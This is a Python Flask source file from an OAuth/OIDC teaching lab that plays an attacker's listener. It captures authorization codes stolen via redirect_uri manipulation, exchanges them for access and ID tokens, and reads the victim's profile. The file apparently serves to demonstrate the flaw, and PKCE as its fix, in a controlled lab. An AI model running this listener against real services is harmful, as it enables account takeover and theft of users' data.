"""
Attacker listener for the OAuth/OIDC lab.   Port 5002

This is NOT part of the real system under test -- it plays the role of a
server controlled by an attacker, used to receive things that should never
reach them (a stolen authorization code) and to show the impact of stealing
them (trading the code for tokens).

Routes
  GET /collect   where a stolen authorization code lands (Attack 1: redirect_uri)
  GET /exchange  attacker trades the most recently captured code for tokens
  GET /          shows what has been captured so far

LAB USE ONLY. Never point redirect_uri tricks at a real, third-party service.
"""
import argparse
import os
import sys

sys.path.insert(0, os.path.dirname(os.path.dirname(os.path.abspath(__file__))))

import requests
from flask import Flask, request

import config
from ui import render_page

app = Flask(__name__)
ROLE = "Attacker Listener"

captured = {"code": None, "source": None}


@app.route("/")
def index():
    body = """<h2>Attacker listener</h2>
    {% if code %}
      <p>Captured authorization code (stolen via {{ source }}):</p>
      <pre>{{ code }}</pre>
      <p><a class="btn" href="/exchange">Trade this code for tokens</a></p>
    {% else %}
      <p>Nothing captured yet. Waiting for a victim to be redirected here.</p>
    {% endif %}"""
    return render_page(ROLE, "Attacker", body, code=captured["code"], source=captured["source"])


@app.route("/collect")
def collect():
    """Attack 1: this is the URL the victim's browser lands on after the AS
    redirects here instead of to the client's real /callback."""
    code = request.args.get("code")
    if code:
        captured["code"] = code
        captured["source"] = "redirect_uri manipulation"
    body = """<h2>Thanks for visiting!</h2>
    <p>(In a real attack this page would show the victim something harmless,
    like a 404 or a redirect onward, so they never notice. We show the
    captured code here for the demo instead.)</p>
    <pre>code = {{ code }}</pre>
    <p><a class="btn" href="/exchange">Trade this code for tokens</a></p>"""
    return render_page(ROLE, "Collected", body, code=code)


@app.route("/exchange")
def exchange():
    """Shows the impact: the attacker uses the stolen code to get an access
    token and an ID token, then reads the victim's profile.

    NOTE ON REALISM: exchanging a code requires the client_secret. A real
    public client (SPA / mobile app) has no secret, which is exactly why
    PKCE (Attack 3) is required for them. Here we use the client_secret
    only to demonstrate the consequence of the redirect_uri bug; the report
    should explain this nuance.
    """
    if not captured["code"]:
        return render_page(ROLE, "No code", "<h2>No code captured yet.</h2><a href='/'>Back</a>")

    resp = requests.post(f"{config.AS_URL}/token", data={
        "grant_type": "authorization_code",
        "code": captured["code"],
        "redirect_uri": request.args.get("redirect_uri") or f"{config.ATTACKER_URL}/collect",
        "client_id": config.CLIENT_ID,
        "client_secret": config.CLIENT_SECRET,
    })
    if resp.status_code != 200:
        body = """<h2>Exchange failed (attack blocked)</h2><pre>{{ detail }}</pre><a href="/">Back</a>"""
        return render_page(ROLE, "Blocked", body, detail=resp.text)

    tokens = resp.json()
    profile = requests.get(f"{config.AS_URL}/userinfo",
                           headers={"Authorization": f"Bearer {tokens['access_token']}"}).json()
    body = """<h2>Attack succeeded</h2>
    <p>Stolen access token was accepted and returned the victim's profile:</p>
    <pre>{{ profile }}</pre>"""
    return render_page(ROLE, "Success", body, profile=profile)


if __name__ == "__main__":
    parser = argparse.ArgumentParser(description="OAuth/OIDC lab: attacker listener")
    parser.add_argument("--mode", choices=["vulnerable", "fixed"], help="overrides LAB_MODE (cosmetic here)")
    args = parser.parse_args()
    if args.mode:
        config.set_mode(args.mode)
    print(f"[ATTACKER] http://localhost:{config.ATTACKER_PORT}")
    app.run(host=config.HOST, port=config.ATTACKER_PORT, debug=False)